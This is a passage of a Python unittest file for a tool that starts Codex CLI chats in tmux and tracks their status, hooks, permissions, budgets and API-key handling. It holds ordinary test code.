            self.skipTest('Node is required for the npm wrapper')
        folder = self.tmp / 'npm path'
        js = folder / 'node_modules' / '@openai' / 'codex' / 'bin' / 'codex.js'
        js.parent.mkdir(parents=True)
        js.write_text('process.stdout.write(JSON.stringify(process.argv.slice(2)))')
        wrapper = folder / 'codex.cmd'
        wrapper.write_text('@exit /b 99')
        prompt = 'first\r\n\r\n    a = "two  spaces"\n\tend  '
        sb = self.sb
        with mock.patch.object(sb, '_which', return_value=node), mock.patch.object(sb, 'codex_exe', return_value=str(wrapper)):
            sb._win_codex_check()
            for extra in ({}, {'fork': SID_X}, {'resume': SID_X}):
                argv = self.sb.codex_argv(dict(cwd=str(folder), prompt=prompt, **extra), str(wrapper))
                received = []

                def launch(args, **kwargs):
                    process = subprocess.run(args, cwd=kwargs['cwd'], capture_output=True, timeout=10, check=True,
                                             creationflags=subprocess.CREATE_NO_WINDOW)
                    received.append(json.loads(process.stdout))
                    return process

                rec = dict(cwd=str(folder), prompt=prompt, account='personal', **extra)
                with mock.patch.object(sb, 'codex_run_get', return_value=rec), \
                     mock.patch.object(sb, 'codex_run_update'), \
                     mock.patch.object(sb, 'any_account', return_value=dict(id='personal', agent=sb.AGENT_CODEX)), \
                     mock.patch.object(sb, 'codex_env', return_value={}), \
                     mock.patch.object(sb, 'codex_tool_flags', return_value=[]), \
                     mock.patch.object(sb, 'codex_own_flags', return_value=[]):
                    self.assertEqual(sb.codex_run_main('a' * 20, io.StringIO(), launch), 0)
                self.assertEqual(received, [argv[2:]])
                self.assertEqual(received[0].count(prompt), 1)

    def test_start_keeps_the_first_message_as_one_verbatim_argument(self):
        self.add()
        text = 'Check this:\n\ndef example():\n    return "two  spaces"'
        r = self.start(prompt=text)
        res = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())
        rec = self.sb.codex_run_get(res['bg_id'])
        self.assertEqual(self.sb.codex_argv(rec, 'codex')[-2:], ['--', text])

    def test_a_start_runs_codex_in_switchboards_own_tmux(self):
        self.add()
        r = self.start(codex={'model': 'gpt-5.5-codex', 'effort': 'high', 'sandbox': 'workspace-write', 'search': True})
        res = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())
        self.assertEqual(res['state'], 'done')
        self.assertTrue(self.sb.CODEX_RUN_RE.fullmatch(res['bg_id']))
        self.assertTrue(self.sb.TERM_RE.fullmatch(f'term {res["bg_id"]}'))  # the hub's terminal takes it as is
        argv, env = self.run.calls[-1]
        self.assertIn('-S', argv)
        self.assertEqual(argv[argv.index('-S') + 1], str(self.tmp / 'sbhome' / 'codex' / 'tmux.sock'))
        self.assertEqual(argv[-2:], ['codex-run', res['bg_id']])
        self.assertNotIn('OPENAI_API_KEY', env)
        rec = self.sb.codex_run_get(res['bg_id'])
        self.assertEqual((rec['account'], rec['cwd'], rec['prompt']), ('personal', str(self.root / 'proj'), 'Fix the tests'))
        self.assertEqual(self.sb.codex_argv(rec, 'codex'),
                         ['codex', '--no-daemon', '-C', str(self.root / 'proj'), '-m', 'gpt-5.5-codex', '-c',
                          'model_reasoning_effort="high"', '-s', 'workspace-write', '--search', '--', 'Fix the tests'])
        conf = (self.tmp / 'sbhome' / 'codex' / 'tmux.conf').read_text()
        self.assertIn('set -g prefix None', conf)
        self.assertIn('set -g status off', conf)
        self.assertIn('set -g mouse on', conf.splitlines())

    def test_final_write_failure_does_not_repeat_the_launch(self):
        self.add()
        sb, jid = self.sb, '0123456789ab'
        save = sb._jput
        def full(path, record, **kw):
            if path.name.endswith('.result.json') and record.get('state') == 'done':
                raise OSError('full')
            return save(path, record, **kw)
        with mock.patch.object(sb, '_jput', full):
            self.assertEqual(self.start(job=jid)['job'], jid)
            self.assertEqual(self.start(job=jid)['job'], jid)
        self.assertEqual(len([r for r in sb.codex_runs() if r.get('start_job') == jid]), 1)

    def test_interrupted_start_uses_exact_run_only(self):
        self.add()
        jid = '0123456789ab'
        self.start(job=jid)
        sb = self.sb
        run = next(r['run'] for r in sb.codex_runs() if r.get('start_job') == jid)
        result = sb.paths_q()['queue'] / (jid + '.result.json')
        sb._jput(result, dict(state='running', started=NOW, codex_run=run))
        ask = lambda: sb.rpc_jobs('job', dict(id=jid), NOW + sb.JOB_RUNNING_TTL + 1, None)
        sid = 'aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa'
        sb.codex_run_update(run, dict(sid=sid, start_job='bbbbbbbbbbbb'))
        self.assertTrue(ask()['unclear'])
        sb.codex_run_update(run, dict(start_job=jid))
        self.assertEqual(ask()['sid'], sid)
        sb.codex_run_hook(run, 'SessionStart', 'bbbbbbbb-bbbb-bbbb-bbbb-bbbbbbbbbbbb',
                          dict(sid='bbbbbbbb-bbbb-bbbb-bbbb-bbbbbbbbbbbb'), NOW + 1)
        self.assertEqual(ask()['sid'], sid)
        result.unlink()
        self.assertEqual(ask()['sid'], sid)

    def test_a_start_with_the_servers_job_id_can_be_asked_about_while_it_starts(self):
        self.add()
        job, run, seen = {'verb': 'job', 'id': '0123456789ab'}, self.run, []

        def slow(argv, **kw):
            if 'new-session' in argv:
                seen.append(self.sb.rpc(job, NOW, agents=[]).get('state'))
            return run(argv, **kw)
        self.run = slow
        self.run.alive = run.alive
        self.assertEqual(self.start(job='0123456789ab')['job'], '0123456789ab')
        self.assertEqual((seen, self.sb.rpc(job, NOW, agents=[])['state']), (['running'], 'done'))
        with self.assertRaises(ValueError):
            self.start(job='../../x')

    def test_a_folder_outside_the_claude_folder_is_asked_about_first(self):
        self.add()
        with self.assertRaises(self.sb.TrustNeeded):
            self.start(folder='~/work')
        self.start(folder='~/work', trust=True)
        self.start(folder='~/work')  # asked once

    def test_start_needs_codex_and_tmux(self):
        self.add()
        os.environ['SB_CODEX_EXE'] = str(self.tmp / 'nope')
        with self.assertRaises(ValueError) as e:
            self.start()
        self.assertIn('npm i -g @openai/codex', str(e.exception))

    @unittest.skipIf(os.name == 'nt', 'Codex chats run on macOS and Linux')
    def test_a_start_that_codex_refuses_is_told_at_once_in_its_words(self):
        self.add()
        ended = lambda rc: lambda *a, **kw: type('R', (), {'returncode': rc, 'stdout': '', 'stderr': ''})()
        screen = "error: the argument '--approve-for-me' cannot be used with '--sandbox <SANDBOX_MODE>'\n\nUsage: codex [OPTIONS]\n"

        def tmux(argv, **kw):
            r = self.run(argv, **kw)
            if 'new-session' in argv:  # what runs in the terminal: Codex, which ends with exit code 2
                with mock.patch.object(self.sb.subprocess, 'run', side_effect=lambda a, **k: type('R', (), {
                        'returncode': 0 if 'capture-pane' in a else 2, 'stdout': screen if 'capture-pane' in a else '', 'stderr': ''})()):
                    self.sb.codex_run_main(argv[-1], out=io.StringIO())
            return r
        (Path(self.sb.codex_accounts()[0]['home']) / 'signed-in-marker').write_text('')
        job, t = 'ab' * 6, time.time()
        with self.assertRaises(self.sb.RpcError) as e:
            self.sb.codex_start({'verb': 'start', 'agent': 'codex', 'folder': 'proj', 'prompt': 'Fix the tests', 'job': job}, NOW, runner=tmux,
                                trust=lambda home, folder: None, wait_sid=10)
        self.assertLess(time.time() - t, 5)
        want = "Codex didn't start: the argument '--approve-for-me' cannot be used with '--sandbox <SANDBOX_MODE>'"
        self.assertEqual(str(e.exception), want)
        got = [json.loads(p.read_text()) for p in (self.tmp / 'sbhome' / 'queue').glob('*.result.json')]
        self.assertEqual([(g['state'], g['error']) for g in got], [('error', want)])
        run = self.sb.codex_runs()[0]
        self.assertEqual((run['status'], run['rc'], run['refused']), ('stopped', 2, want))
        # a chat that ran and ended is no refusal, whatever its exit code
        said = []
        self.sb._jput(self.sb._codex_run_path(run['run']), dict(run, refused=None, codex_pid=77))
        with mock.patch.object(self.sb, 'codex_run_update', side_effect=lambda r, f: said.append(f)):
            self.sb.codex_run_main(run['run'], out=io.StringIO(), run_proc=ended(1))
        self.assertNotIn('refused', said[-1])

    def launched(self, steps, wait_sid=0.5, mode='resume'):
        """Go on with a chat while its terminal writes `steps` ((seconds, fields)) down: (the answer or the refusal, seconds)."""
        if not self.sb.codex_accounts():
            self.add()
        (Path(self.sb.codex_accounts()[0]['home']) / 'signed-in-marker').write_text('')

        def tmux(argv, **kw):
            r = self.run(argv, **kw)
            if 'new-session' in argv:
                for after, fields in steps:
                    t = threading.Timer(after, self.sb.codex_run_update, (argv[-1], fields))
                    t.start()
                    self.addCleanup(t.join)
            return r
        rec, t = {'account': 'personal', 'cwd': str(self.tmp), 'name': 'n', 'opts': {}, mode: SID_X}, time.time()
        try:
            got = self.sb.codex_launch(rec, NOW, runner=tmux, wait_sid=wait_sid)
        except self.sb.RpcError as e:
            got = str(e)
        return got, time.time() - t

    @unittest.skipIf(os.name == 'nt', 'uses tmux; Windows has a terminal of its own (test_codex_windows)')
    def test_a_late_refusal_is_told_and_a_good_start_waits_no_longer(self):  # (#733)
        put = self.sb._jput
        def fail_rewrite(path, row, *args, **kwargs):
            if row.get('pending_codex') and path.exists():
                raise OSError('no room after launch')
            return put(path, row, *args, **kwargs)

        for mode in ('resume', 'fork'):
            with mock.patch.object(self.sb, 'CODEX_SLOW_S', -0.9), mock.patch.object(self.sb, '_jput', fail_rewrite):
                ticket, _ = self.launched([], wait_sid=0.1, mode=mode)
            req = {'id': ticket['job']}
            pending = self.sb.rpc_jobs('job', req, NOW, lambda: [])
            self.assertEqual(pending['state'], 'running')
            self.sb.codex_run_update(pending['pending_codex'], {'refused': 'Late refusal', 'ended': NOW + 8})
            reply = self.sb.rpc_jobs('job', req, NOW + 9, lambda: [])
            self.assertEqual((reply['state'], reply['error']), ('error', 'Late refusal'))
        got, slow = self.launched([(1.2, {'status': 'stopped', 'ended': 1, 'rc': 1, 'refused': "Codex didn't start: no"})])
        self.assertEqual(got, "Codex didn't start: no")
        got, took = self.launched([(0.1, {'up': True})])
        self.assertTrue(got['ok'])
        self.assertLess(took, slow)  # (against the slow one, not a clock: a busy computer makes both longer)

    @unittest.skipIf(os.name == 'nt', 'uses tmux; Windows has a terminal of its own (test_codex_windows)')
    def test_a_run_that_ended_before_codex_came_up_did_not_start(self):  # (#733)
        no_key = 'This account has no API key yet.'
        for fields, want in (({'error': no_key}, no_key), ({'rc': 101}, "Codex didn't start, and didn't say why."),
                             ({'rc': None, 'error': "Couldn't start Codex here (No such file)."}, "Couldn't start Codex here (No such file).")):
            self.assertEqual(self.launched([(0, dict(fields, status='stopped', ended=1))])[0], want)
        for fields in ({'rc': 0}, {'rc': 1, 'up': True}, {'rc': 1, 'codex_pid': 77}):  # it ran, and ended
            self.assertTrue(self.launched([(0, dict(fields, status='stopped', ended=1))])[0]['ok'], fields)

    @unittest.skipIf(sys.platform == 'win32', 'no terminals like this on Windows')
    def test_codex_is_up_once_it_reads_its_terminal_key_by_key(self):
        import pty
        import tty
        self.add()
        self.start()
        run = self.sb.codex_runs()[0]['run']
        a, b = pty.openpty()
        self.addCleanup(os.close, a)
        self.addCleanup(os.close, b)
        ended = threading.Event()
        inspected = threading.Event()
        import termios
        read = termios.tcgetattr
        canonical = 0

        def inspect(fd):
            nonlocal canonical
            mode = read(fd)
            if fd == b and mode[3] & termios.ICANON:
                canonical += 1
                # The next poll proves the watcher processed the first read.
                if canonical == 2:
                    inspected.set()
            return mode

        with mock.patch.object(termios, 'tcgetattr', inspect):
            t = threading.Thread(target=self.sb.codex_watch_up, args=(run, ended, b))
            t.start()
            try:
                self.assertTrue(inspected.wait(10))
                self.assertNotIn('up', self.sb.codex_run_get(run))
                tty.setraw(b)
                t.join(10)
                self.assertFalse(t.is_alive())
            finally:
                ended.set()
                t.join(10)
        self.assertTrue(self.sb.codex_run_get(run)['up'])

    def test_the_run_wrapper_brings_the_key_from_the_keychain(self):
        self.add(auth='api_key')
        self.sb.codex_alive = lambda runner=None: self.run.alive
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        out = io.StringIO()
        self.sb.sys.stdin = io.StringIO('\n')
        try:
            self.assertEqual(self.sb.codex_run_main(run, out=out), 1)  # no key yet: says so, runs nothing
        finally:
            self.sb.sys.stdin = sys.__stdin__
        self.assertIn('no API key', out.getvalue())
        self.keys.set('account-personal', 'OPENAI_API_KEY', SECRET)
        self.sb._KEY_CACHE.clear()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        got = {}

        def proc(argv, env, cwd):
            got.update(argv=argv, env=env, cwd=cwd)

            class R:
                returncode = 0
            return R()
        self.assertEqual(self.sb.codex_run_main(run, out=io.StringIO(), run_proc=proc), 0)
        self.assertEqual(got['env']['OPENAI_API_KEY'], SECRET)
        self.assertEqual(got['env']['SB_CODEX_RUN'], run)
        self.assertNotIn(SECRET, ' '.join(got['argv']))
        self.assertEqual(self.sb.codex_run_get(run)['status'], 'stopped')
        self.assertNotIn(SECRET, (self.tmp / 'sbhome' / 'state' / 'codex' / 'runs' / f'{run}.json').read_text())

    hook_env = {}

    def hook(self, ev, run=None, home=None, at=0, **kw):
        env = dict({'CODEX_HOME': str(home or self.chome('personal'))}, **self.hook_env)
        if run:
            env['SB_CODEX_RUN'] = run
        inp = dict({'session_id': SID_X, 'hook_event_name': ev, 'cwd': str(self.root / 'proj'), 'model': 'gpt-5.5-codex',
                    'transcript_path': None, 'permission_mode': 'default'}, **kw)
        return self.sb.codex_hook(inp, NOW + at, env=env, ping=self.pings.append, budget={'blocking': False, 'block': None})

    def test_a_turn_that_ended_in_an_error_is_not_left_busy(self):
        self.add()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        tp = rollout(self.chome('personal') / 'sessions' / '2026' / '12' / '18' / f'rollout-x-{SID_X}.jsonl', SID_X, str(self.root / 'proj'))
        self.hook('SessionStart', run, source='startup', transcript_path=tp)
        self.hook('UserPromptSubmit', run, prompt='Fix the tests', transcript_path=tp)
        os.utime(tp, (NOW - 5, NOW - 5))  # the transcript is from before the prompt: the turn is still starting
        self.assertEqual(self.sb.codex_rows(NOW, alive={run})[0]['status'], 'busy')
        rec = self.sb.codex_run_get(run)
        self.assertTrue(self.sb.rpc_codex('busy', {}, NOW, rec, alive={run})['live'])
        os.utime(tp, (NOW + 5, NOW + 5))  # then task_complete with no Stop hook (a 401 from the API, seen live)
        self.assertEqual(self.sb.codex_rows(NOW + 6, alive={run})[0]['status'], 'idle')
        self.assertFalse(self.sb.rpc_codex('busy', {}, NOW + 6, rec, alive={run})['live'])  # so Stop just stops it

    def test_the_server_says_codex_for_a_codex_reply(self):
        b = {'live': True, 'replying': True, 'subagents': [], 'commands': [], 'pending': [], 'lasting': [],
             'summary': 'Codex is still replying.'}
        me = type('M', (), {'busy': lambda self, *a: b, '_stays_up': staticmethod(lambda b: False)})()
        r = server.App.busy_need(me, 'm', SID_X, None, server.BUSY_THEN['stop'])
        self.assertEqual(r['error'], 'Codex is still replying. Stop it when Codex finishes, or now, which cuts the reply off.')

    def test_the_cap_is_for_chats_that_are_not_running(self):
        self.add()
        cap, runs = self.sb.CODEX_LIST_MAX, self.sb.codex_state() / 'runs'
        runs.mkdir(parents=True, exist_ok=True)
        for i in range(cap + 5):  # the oldest one runs, and the newest are past the cap by themselves
            run, sid = f'{i:020x}', f'{i:08x}-0000-0000-0000-000000000000'
            (runs / f'{run}.json').write_text(json.dumps({'run': run, 'sid': sid, 'account': 'personal', 'status': 'idle' if not i else 'stopped',
                                                          'created': NOW - 9000 + i, 'cwd': str(self.root / 'proj')}))
        rows = self.sb.codex_rows(NOW, alive={'0' * 20})
        self.assertEqual((len(rows), rows[-1]['bg_id'], rows[-1]['status'], rows[-1]['title']), (cap + 1, '0' * 20, 'idle', 'Codex chat'))
        self.assertEqual(len(self.sb.codex_rows(NOW, alive=set())), cap)

    def test_hooks_say_what_a_chat_is_doing(self):
        self.add()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        tp = rollout(self.chome('personal') / 'sessions' / '2026' / '12' / '16' / f'rollout-x-{SID_X}.jsonl', SID_X, str(self.root / 'proj'),
                     rl={'limit_id': 'codex', 'primary': {'used_percent': 20.0, 'window_minutes': 300, 'resets_at': NOW + 600},
                         'secondary': None})
        self.assertIsNone(self.hook('SessionStart', run, source='startup', transcript_path=tp))
        self.assertEqual(self.sb.codex_run_get(run)['sid'], SID_X)
        self.hook('UserPromptSubmit', run, prompt='Fix the tests', transcript_path=tp)
        rows = self.sb.codex_rows(NOW, alive={run})
        self.assertEqual((rows[0]['sid'], rows[0]['status'], rows[0]['kind'], rows[0]['bg_id'], rows[0]['agent']),
                         (SID_X, 'busy', 'background', run, 'codex'))
        self.hook('PermissionRequest', run, transcript_path=tp)
        self.assertEqual(self.sb.codex_rows(NOW, alive={run})[0]['status'], 'waiting')
        self.assertEqual(self.hook('Stop', run, transcript_path=tp, stop_hook_active=False), {})  # Codex wants JSON there
        row = self.sb.codex_rows(NOW, alive={run})[0]
        self.assertEqual((row['status'], row['model'], row['ctx'], row['limit'], row['title']),
                         ('idle', 'gpt-5.5-codex', 9100, 258400, 'Fix the tests'))
        self.assertEqual(row['flags']['effort'], 'high')
        self.assertEqual(row['last_ts'], self.sb._ts('2026-12-17T01:39:32.393Z'))  # a number, as in a Claude row
        self.assertEqual(self.sb.codex_sighting('personal')['five_hour'], 20.0)
        self.assertEqual(self.sb.codex_rows(NOW, alive=set())[0]['status'], 'stopped')  # its tmux went away
        self.assertEqual([p['why'] for p in self.pings], ['start', 'prompt', 'wait', 'stop'])
        self.assertTrue(all(p['agent'] == 'codex' and p['account'] == 'personal' for p in self.pings))

    def chat(self, model='gpt-6.3-astra', **opts):
        """A running chat mid-turn: its run, its transcript, and a way to add lines to it (seconds after NOW)."""
        self.add()
        r = self.start(**({'codex': opts} if opts else {}))
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        tp = rollout(self.chome('personal') / 'sessions' / '2026' / '12' / '18' / f'rollout-2026-12-18T10-00-00-{SID_X}.jsonl', SID_X,
                     str(self.root / 'proj'), done=False, model=model)
        self.hook('SessionStart', run, source='startup', transcript_path=tp)
        self.hook('UserPromptSubmit', run, prompt='Fix the tests', transcript_path=tp)

        def write(at, typ, **p):
            stamp = datetime.datetime.fromtimestamp(NOW + at, datetime.timezone.utc).isoformat().replace('+00:00', 'Z')
            with open(tp, 'a') as f:
                f.write(json.dumps({'timestamp': stamp, 'type': typ, 'payload': p}) + '\n')
            os.utime(tp, (NOW + at, NOW + at))
        return run, tp, write

    def row(self, run, at, **kw):
        return self.sb.codex_rows(NOW + at, alive={run}, **kw)[0]

    def tokens(self, write, at, total):
        write(at, 'event_msg', type='token_count', info={'total_token_usage': {'total_tokens': total},
              'last_token_usage': {'input_tokens': 9000, 'total_tokens': 9100}, 'model_context_window': 258400}, rate_limits=None)

    def test_its_cache_lives_half_an_hour_from_the_last_request(self):
        run, tp, write = self.chat()
        self.tokens(write, 10, 500)
        self.tokens(write, 60, 500)  # the same totals again: only the limits were read, no request
        row = self.row(run, 70)
        self.assertEqual((row['cache_expires_at'], row['cache_ttl'], row['cold'], row['cache_left']), (NOW + 10 + 1800, 1800, False, 1740))
        row = self.row(run, 1811)
        self.assertEqual((row['cold'], row['cache_left']), (True, 0))

    def test_an_older_models_cache_is_not_guessed(self):
        for m, want in (('gpt-6.3-astra', 1800), ('gpt-5.6', 1800), ('gpt-6', 1800), ('gpt-5.5-codex', None), ('gpt-5', None),
                        ('o4-mini', None), (None, None)):
            self.assertEqual(self.sb.codex_cache_ttl(m), want, m)

    def test_a_turn_says_when_it_began(self):
        run, tp, write = self.chat()
        write(3, 'event_msg', type='task_started', turn_id='t2', started_at=int(NOW) + 3)
        self.assertEqual(self.row(run, 4)['turn_started'], int(NOW) + 3)
        write(9, 'event_msg', type='task_complete', turn_id='t2')
        row = self.row(run, 10)
        self.assertEqual((row['status'], row['turn_started']), ('idle', None))

    def test_a_granted_permission_is_no_longer_waiting(self):
        run, tp, write = self.chat()
        write(1, 'response_item', type='function_call', call_id='c1', name='shell')
        self.hook('PermissionRequest', run, transcript_path=tp, tool_name='Bash', tool_input={'command': 'npm  test'})
        self.assertEqual(self.pings[-1]['kind'], 'permission_prompt')  # the server shows it at once
        row = self.row(run, 2)
        self.assertEqual((row['status'], row['needs']), ('waiting', 'OK to run npm test'))
        write(5, 'response_item', type='function_call_output', call_id='c1', output='ok')
        row = self.row(run, 6)
        self.assertEqual((row['status'], row.get('needs')), ('busy', None))
        write(7, 'event_msg', type='turn_aborted', turn_id='t1')
        self.assertEqual(self.row(run, 8)['status'], 'idle')

    def said(self, run, at):
        """What the list, `busy` and `report` say of it: (status, still replying, its turn is open, its last words)."""
        rec = self.sb.codex_run_get(run)
        r = self.sb.rpc_report({'sid': SID_X})
        return self.row(run, at)['status'], self.sb.rpc_codex('busy', {}, NOW + at, rec, alive={run})['live'], r['open'], r['text']

    def test_a_turn_goes_on_after_its_context_was_compacted(self):  # (#938)
        run, tp, write = self.chat()
        for n, at in ((0, 0), (1, 100)):  # after its start, and after a message
            if n:
                self.hook('SessionStart', run, source='resume', transcript_path=tp)
                self.hook('UserPromptSubmit', run, prompt='And the docs?', transcript_path=tp)
                write(at, 'event_msg', type='task_started', turn_id='t2')
            write(at + 1, 'event_msg', type='agent_message', message='I will read the files first.')
            write(at + 2, 'compacted', message='')
            self.hook('SessionStart', run, source='compact', transcript_path=tp)
            self.assertEqual(self.said(run, at + 3), ('busy', True, True, 'I will read the files first.'))
            write(at + 4, 'response_item', type='function_call', call_id=f'c{n}', name='shell')
            self.assertEqual(self.said(run, at + 5), ('busy', True, True, 'I will read the files first.'))
            write(at + 6, 'event_msg', type='agent_message', message=f'All read, {n}.')
            self.hook('Stop', run, transcript_path=tp)
            write(at + 7, 'event_msg', type='task_complete', turn_id=f't{n + 1}')
            self.assertEqual(self.said(run, at + 8), ('idle', False, False, f'All read, {n}.'))
        self.hook('SessionStart', run, source='compact', transcript_path=tp)  # /compact between two turns
        self.assertEqual(self.row(run, 200)['status'], 'idle')

    def test_a_compaction_while_it_waits_for_a_permission(self):  # (#938)
        for given in (False, True):
            with self.subTest(given=given):
                self.setUp()
                run, tp, write = self.chat()
                write(1, 'response_item', type='function_call', call_id='c1', name='shell')
                self.hook('PermissionRequest', run, at=2, transcript_path=tp, tool_name='Bash', tool_input={'command': 'npm test'})
                if given:
                    write(3, 'response_item', type='function_call_output', call_id='c1', output='ok')
                write(4, 'compacted', message='x' * 600000)
                self.hook('SessionStart', run, at=5, source='compact', transcript_path=tp)
                row = self.row(run, 6)
                self.assertEqual((row['status'], row.get('needs')), ('busy', None) if given else ('waiting', 'OK to run npm test'))

    def test_an_old_stop_cannot_hide_a_permission(self):
        run, tp, write = self.chat()
        self.hook('PermissionRequest', run, at=4, transcript_path=tp, tool_name='Bash', tool_input={'command': 'ls'})
        self.hook('Stop', run, at=2, transcript_path=tp)
        self.assertEqual(self.row(run, 5)['status'], 'waiting')

    def test_a_chat_that_waits_says_when_its_turn_began(self):  # (#938)
        run, tp, write = self.chat()
        write(3, 'event_msg', type='task_started', turn_id='t2', started_at=int(NOW) + 3)
        self.hook('PermissionRequest', run, at=4, transcript_path=tp, tool_name='Bash', tool_input={'command': 'npm test'})
        row = self.row(run, 5)
        self.assertEqual((row['status'], row['turn_started']), ('waiting', int(NOW) + 3))

    def test_a_compaction_after_a_turn_that_ended_in_an_error(self):  # (#938)
        run, tp, write = self.chat()
        write(3, 'event_msg', type='task_complete', turn_id='t1')  # no Stop
        self.hook('SessionStart', run, at=5, source='compact', transcript_path=tp)
        self.assertEqual(self.said(run, 6)[:3], ('idle', False, False))

    def test_an_old_record_without_turns_is_over_at_stop(self):  # (#938)
        run, tp, write = self.chat()
        said = lambda role, text: {'type': 'message', 'role': role, 'content': [{'type': 'input_text', 'text': text}]}  # noqa: E731
        lines = Path(tp).read_text().splitlines()[:1]
        Path(tp).write_text('\n'.join(lines) + '\n')
        write(1, 'response_item', **said('user', 'Fix the tests'))
        write(2, 'response_item', **said('assistant', 'Fixed.'))
        self.assertEqual(self.sb.codex_head(tp)['style'], 'messages')
        self.hook('Stop', run, at=3, transcript_path=tp)
        write(4, 'response_item', **said('assistant', 'x' * 5000))
        for tail in (self.sb.CODEX_TAIL, 3000):
            with mock.patch.object(self.sb, 'CODEX_TAIL', tail):
                self.assertEqual(self.row(run, 5)['status'], 'idle')

    def test_a_compaction_is_the_first_thing_heard_of_a_chat(self):
        self.add()
        self.hook('SessionStart', source='compact')
        self.assertEqual(self.sb.codex_rows(NOW, alive=set())[0]['status'], 'busy')

    def test_a_turn_another_hook_sent_back_to_work(self):  # (#938)
        run, tp, write = self.chat()
        os.utime(tp, (NOW - 1, NOW - 1))
        self.hook('Stop', run, transcript_path=tp)
        self.assertEqual(self.row(run, 0)['status'], 'idle')
        write(5, 'response_item', type='function_call', call_id='c1', name='shell')
        self.assertEqual(self.said(run, 6)[:3], ('busy', True, True))
        write(7, 'event_msg', type='task_complete', turn_id='t1')
        self.assertEqual(self.said(run, 8)[:3], ('idle', False, False))

    def test_a_turn_that_began_further_back_than_is_read(self):  # (#938)
        run, tp, write = self.chat()
        write(1, 'event_msg', type='agent_message', message='x' * 5000)
        with mock.patch.object(self.sb._read_tail_lines, '__defaults__', (3000,)), mock.patch.object(self.sb, 'TAIL_BYTES', 3000):
            self.assertTrue(self.sb.rpc_report({'sid': SID_X})['open'])
            write(2, 'event_msg', type='task_complete', turn_id='t1')
            self.assertFalse(self.sb.rpc_report({'sid': SID_X})['open'])

    def test_a_cold_one_is_never_stopped_by_itself(self):
        why = features.Reaper.auto_refusal({'online': True, 'features': ['stop_if_idle']}, {'agent': 'codex'}, NOW)
        self.assertEqual(why, 'Codex chats are only stopped when you ask')

    def test_it_waits_while_another_tool_still_does(self):
        run, tp, write = self.chat()
        write(1, 'response_item', type='function_call', call_id='c1', name='shell')
        write(1, 'response_item', type='function_call', call_id='c2', name='shell')
        self.hook('PermissionRequest', run, transcript_path=tp)
        write(5, 'response_item', type='function_call_output', call_id='c1', output='ok')
        self.assertEqual(self.row(run, 6)['status'], 'waiting')

    def test_approvals_are_what_its_last_turn_ran_with(self):
        run, tp, write = self.chat()
        self.assertEqual(self.row(run, 1)['now']['perm'], 'default')
        write(2, 'turn_context', turn_id='t2', approval_policy='never', model='gpt-6.3-astra', effort='medium')
        row = self.row(run, 3)
        self.assertEqual(row['now']['perm'], 'dontAsk')
        self.assertEqual(flags.view(row)['summary'], 'GPT-6.3-Astra · Medium · Never asks')

    def test_its_memory_is_everything_under_it(self):
        procs = {10: {'ppid': 1, 'mb': 5}, 11: {'ppid': 10, 'mb': 100}, 12: {'ppid': 11, 'mb': 20.5}, 13: {'ppid': 1, 'mb': 900}}
        self.assertEqual(self.sb.codex_mb(10, procs), 125)
        self.assertIsNone(self.sb.codex_mb(99, procs))
        self.assertIsNone(self.sb.codex_mb(10, None))

    def test_credits_lose_the_zeros_that_say_nothing(self):
        for raw, want in (('2500.0000000000', '2500'), ('12.50', '12.5'), ('0.0000', '0'), ('100', '100'), ('lots', 'lots'), (None, None)):
            self.assertEqual((self.sb.plain_count(raw), fleet.plain_count(raw)), (want, want))

    def test_the_name_codex_gave_it_is_the_title(self):
        self.add()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        (self.chome('personal') / 'session_index.jsonl').write_text(json.dumps({'id': SID_X, 'thread_name': 'Flaky test fix'}) + '\n')
        self.hook('SessionStart', run)
        self.assertEqual(self.sb.codex_rows(NOW, alive={run})[0]['title'], 'Flaky test fix')

    def test_a_chat_switchboard_did_not_start_is_a_terminal_chat(self):
        self.add()
        self.hook('SessionStart')
        self.hook('UserPromptSubmit', prompt='hi')
        row = self.sb.codex_rows(NOW, alive=set())[0]
        self.assertEqual((row['kind'], row['status'], row['bg_id']), ('interactive', 'busy', None))
        self.hook('SessionEnd')
        self.assertEqual(self.sb.codex_rows(NOW, alive=set())[0]['status'], 'stopped')

    def test_a_folder_that_is_not_an_accounts_is_left_alone(self):
        self.add()
        out = self.hook('Stop', home=self.home / '.codex')
        self.assertEqual(out, {})
        self.assertEqual(list((self.tmp / 'sbhome' / 'state' / 'codex' / 'ext').glob('*')), [])
        self.assertEqual(self.pings, [])

    def test_the_hard_limit_blocks_a_prompt(self):
        self.add()
        b = {'blocking': True, 'block': 'Over the daily budget.', 'over_budget': True, 'day': '2026-12-16'}
        self.sb.budget_put(b, NOW, 'personal')
        out = self.sb.codex_hook({'session_id': SID_X, 'hook_event_name': 'UserPromptSubmit', 'prompt': 'more'}, NOW,
                                 env={'CODEX_HOME': str(self.chome('personal'))}, ping=self.pings.append)
        self.assertEqual(out['decision'], 'block')
        self.assertIn('budget', out['reason'])
        self.assertEqual(self.pings, [])  # a held prompt is not news
        self.assertIsNone(self.sb.budget_status(NOW, account='default', fetch=lambda: None))  # another account is not held

    def test_new_in_the_terminal_keeps_the_chat_before(self):
        self.add()
        r = self.start(name='Tests')
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.hook('SessionStart', run)
        self.hook('UserPromptSubmit', run, prompt='x')
        self.hook('SessionStart', run, session_id=SID_Y)  # /new, and its first message
        self.hook('UserPromptSubmit', run, prompt='y', session_id=SID_Y)
        self.hook('Stop', run)  # a late word about the one before changes nothing
        rows = {x['sid']: x for x in self.sb.codex_rows(NOW, alive={run})}
        self.assertEqual({k: (x['status'], x['title']) for k, x in rows.items()},
                         {SID_X: ('stopped', 'Tests'), SID_Y: ('busy', 'Codex chat')})
